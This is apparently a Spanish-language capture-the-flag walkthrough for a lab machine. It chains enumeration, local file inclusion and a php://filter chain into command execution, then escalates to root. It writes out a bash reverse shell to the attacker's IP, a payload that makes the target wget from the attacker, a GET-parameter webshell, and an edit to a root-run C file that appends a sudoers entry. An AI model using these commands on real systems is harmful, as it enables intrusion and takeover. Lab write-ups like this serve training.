<img width="509" alt="image" src="https://github.com/user-attachments/assets/17efbc7f-58c3-4ef6-91f6-918f927b1165" />


Empezamos con un **nmap -p- --open -sS -sC -sV --min-rate 2000 -n -vvv -Pn 172.17.0.2**


<img width="420" alt="image" src="https://github.com/user-attachments/assets/1d441298-4f43-42b7-bddd-1f2a064dfdc2" />


Añadimos la ip a nuestro archivo **etc/hosts**


<img width="251" alt="image" src="https://github.com/user-attachments/assets/976f6321-f529-4fd9-8c6e-1945b8dfb84d" />


Entramos por URL en la ip y revisamos la web aunque no encuentro nada raro


<img width="767" alt="image" src="https://github.com/user-attachments/assets/aa2c60f5-dd19-4816-8c38-df5d465301de" />


Realizamos un **gobuster dir -u http://swiss.dl -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -x php,html,txt,zip**


<img width="332" alt="image" src="https://github.com/user-attachments/assets/819e2713-fc81-43c7-8e94-1eb220b8078f" />


Revisamos ambos directorios y no encuentro nada, asi que uso la técnica de **Fuzzing**, **wfuzz -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt --hc 404 --hl 447  -u "http://swiss.dl/index.php?FUZZ"**


<img width="359" alt="image" src="https://github.com/user-attachments/assets/fba51dea-54f6-4857-9940-26d6ac64d2d3" />


Ahora usaré la técnica de **LFI** , **http://172.17.0.2/index.php?file=../../../../../../../../etc/passwd** y encuentro lo siguiente.


<img width="970" alt="image" src="https://github.com/user-attachments/assets/66fbc5e5-3ce4-414c-b257-3af8a242493f" />


ya tenemos los usuarios del sistemas, esta es la vista del código fuente tras ejecutar el comando anterior.


<img width="362" alt="image" src="https://github.com/user-attachments/assets/574ceee8-806e-4397-bee9-ae7bdcc44deb" />


Ahora usaremos un Wrapper de github **php://filter/convert.base64-encode/resource=index.php** y como observamos lo lee perfectamente


<img width="959" alt="image" src="https://github.com/user-attachments/assets/d2233a72-3cee-4e47-81fa-32e965e5fd1a" />


Como lo lee usaremos el siguiiente exploit de github que nos permite ejecutar comandos.


<img width="529" alt="image" src="https://github.com/user-attachments/assets/be6b7181-0964-41a6-b42f-4f5b09d16edb" />


Una vez descargado nos creamos un archivo *.html* con el siguiente contenido **sh -i >& /dev/tcp/172.17.0.1/1122 0>&1** ya que cuando codificamos la cadena para generar la **reverse-shell** si es muy grande el navegador no lo interpreta, así que usaremos esta técnica.


<img width="458" alt="image" src="https://github.com/user-attachments/assets/cc31691a-802c-4a9b-936b-71629b5876c9" />


Ahora generaremos el payload de la siguiente manera **python3 php_filter_chain_generator.py --chain "< ? php system('wget 172.17.0.1'); ? >"**


<img width="377" alt="image" src="https://github.com/user-attachments/assets/1e60b384-f93d-445e-84bf-3b685e4cbe7c" />


Nos levantamos un **python -m http.server 80** para que lo haga por el puerto 80


<img width="233" alt="image" src="https://github.com/user-attachments/assets/53d9ef55-24cf-4a56-8381-ff47cad4371d" />


Ahora ejecutaremos y pegaremos la reverse shell codificada en la url, donde observamos que se ejecuta un código 200.


<img width="820" alt="image" src="https://github.com/user-attachments/assets/4eb9ea65-d36b-42b1-a1d7-124cc90e817c" />
<img width="278" alt="image" src="https://github.com/user-attachments/assets/8cf7b3b0-5c7a-4ce6-8dc9-0757b8106480" />


Ahoa que ya tenemos subido nuestro archivo en el servidor, pondremos nuestra kali en escucha con **nc -lvnp1122** (recordemos cuando generamos el archivo anterior), pero antes para facilitar la tarea de codificación con la explotación vamos a generar el encoding de **python3 php_filter_chain_generator.py --chain '< ? php system($_GET["cmd"]) ? >'** 


<img width="404" alt="image" src="https://github.com/user-attachments/assets/e80eae07-43de-463d-bb3b-3778a32bd53a" />


Ahora para poder usar este comando, lo usaremos de la siguiente manera **http://swiss.dl/index.php?cmd=ls -la %26 id&file=AQUI PEGAREMOS EL ENCODING QUE GENERA**, esto debe de mostrar el **id**, los archivos **ocultos y no ocultos** y ademas una  linea con simbolos


<img width="903" alt="image" src="https://github.com/user-attachments/assets/231f6961-0767-43f2-9878-84169d6d9f1f" />


Una vez que nos sale ya podemos sustituir la primera parte por nuestros comandos como normalmente conocemos y hacemos sin codificarlos, ahora vamos a realizar una **reverse shell**, nos vamos a la web de **PHP reverse shell generator**, buscamos **PHP system** configuramos con nuestra ip y nuestro puerto y lo codificamos en **URLENCODER**, ponemos nuestro kali en escucha por el puerto que queramos yo lo hice por el puerto **1122**, copiamos y lo pegamos la codificacion sustituyendo al **ls -la %26 id** del paso anterior.


<img width="854" alt="image" src="https://github.com/user-attachments/assets/6f648d46-3a5e-41db-ba19-6835a81757ea" />


Debe de quedarte algo asi cuando lo ejecutes ya que el navegador lo interpreta.


<img width="631" alt="image" src="https://github.com/user-attachments/assets/bd6f4fa1-695f-45ce-8f28-05e2b91feec1" />


Nos dara acceso a la máquina donde haremos el tratamiento de la **TTY**


<img width="377" alt="image" src="https://github.com/user-attachments/assets/6d8f2151-949a-485d-b468-302a24a0f2d7" />


Tras investigar la máquina, no he encontrado la manera de escalar privilegios, así que he recurrido a un compañero de profesión **Darksblack**,
quien me ha explicado la forma de escalar privilégios en esta máquina. 

Primero realizamos un **ls** en la ruta **/var/www** y encontramos el siguiente archivo **sendinv2**


<img width="173" alt="image" src="https://github.com/user-attachments/assets/d14af0d4-4606-4698-a687-3e9bd3a9127d" />


Tras intentar leerlo, vemos una pista de un mensaje parcial de lo que hace el archivo.


<img width="478" alt="image" src="https://github.com/user-attachments/assets/f8d00c11-8c0d-4e17-a9aa-656868848889" />


así ejecutaremos primero el archivo **./sendinv2**, y posteriormente en nuestra máquina cambiaremos la ip predeterminada que viene por docker **172.17.0.1** por la que el archivo dice, **ip address del 172.17.0.1/16 dev docker0** , y posteriormente **ip address add 172.17.0.188/16 dev docker0**

<img width="310" alt="image" src="https://github.com/user-attachments/assets/5eabcf3d-85d3-4476-b8bb-63dc4de403b7" />
<img width="302" alt="image" src="https://github.com/user-attachments/assets/884d45df-6778-429d-b4e4-9ad330582c27" />


tras cambiar la Ip, lo que haremos es ejecutar **tcpdump -i docker0**, y esperaremos donde empezará a campurar paquetes.


<img width="184" alt="image" src="https://github.com/user-attachments/assets/37fd113a-3939-4e95-980b-97b0fb89f684" />


Donde observaremos que no puede enviar los datos ya que lo haria a la ip **172.17.0.188** al puerto **7777** lo que debemos hacer es poner en escucha nuestra kali **nc -lvnup 7777**, al ser UDP modificaremos la escucha para que lo haga por UDP.


<img width="227" alt="image" src="https://github.com/user-attachments/assets/cf9f3510-2002-48fc-aff5-801b7cdb6630" />


y empezaremos a obtener datos.


<img width="472" alt="image" src="https://github.com/user-attachments/assets/a90b8a6a-2bf0-47a3-bda2-d957c36bd0d0" />


Ahora debemos de descodificar los datos recibidos, **echo "Pegar aqui la cadena obtenida" | base32 -d** 


<img width="475" alt="image" src="https://github.com/user-attachments/assets/8ec4bc7a-d881-4ae0-9d87-ce48d70940da" />


Volvemos a descodificar el mensaje pero esta vez con **echo "resultado anterior" | base64 -d**


<img width="482" alt="image" src="https://github.com/user-attachments/assets/50f81a8e-1e3c-4f25-8b7d-e3cce2d90c3d" />


Y ya tenemos la contraseña del usuario **Cristal**, accedemos como este usuario y nos situamos el directorio **/home/cristal/**


<img width="112" alt="image" src="https://github.com/user-attachments/assets/fbeb2927-b236-4018-9dcd-ec7536563d75" />


nos traemos el script **pspy64** para ver los procesos que se ejecutan en la máquina donde descubrimos que **systm.c** se ejecuta como **root** y este archivo pertenece al usuario **cristal**

<img width="394" alt="image" src="https://github.com/user-attachments/assets/a64497b1-b5e9-45a9-b38d-f00b7a7e8cc4" />


Ahora vemos que permisos existen sobre estos archivos, asi que realizamos un **ls -la** y vemos que somos **editores** del archivo **systm.c** el cual debemos modificar para ser **root**


<img width="323" alt="image" src="https://github.com/user-attachments/assets/73eed2b2-d764-4396-9d5a-4af2c475e736" />


Abrimos el archivo con **nano systm.c** y añadimos las siguientes lineas al final dentro del **int main**, añadimos la linea **const char *command = "echo 'cristal ALL=(ALL:ALL) ALL' >> /etc/sudoers";** y la linea que lo ejecuta **system(command);**


<img width="344" alt="image" src="https://github.com/user-attachments/assets/6f21ba50-2e71-4769-80d1-568efa0dfb18" />


Tras esperar un minuto si realizamos un **sudo -l** y ponemos la contraseña, nos aparecerá la siguiente información.


<img width="434" alt="image" src="https://github.com/user-attachments/assets/d44c6747-9c8d-46fe-ae2f-36ace27fe0ca" />


Que ya lo único que nos queda es realizar un **sudo su**


<img width="461" alt="image" src="https://github.com/user-attachments/assets/b4741a62-5eea-4c06-a7d5-9850dfd9e884" />

























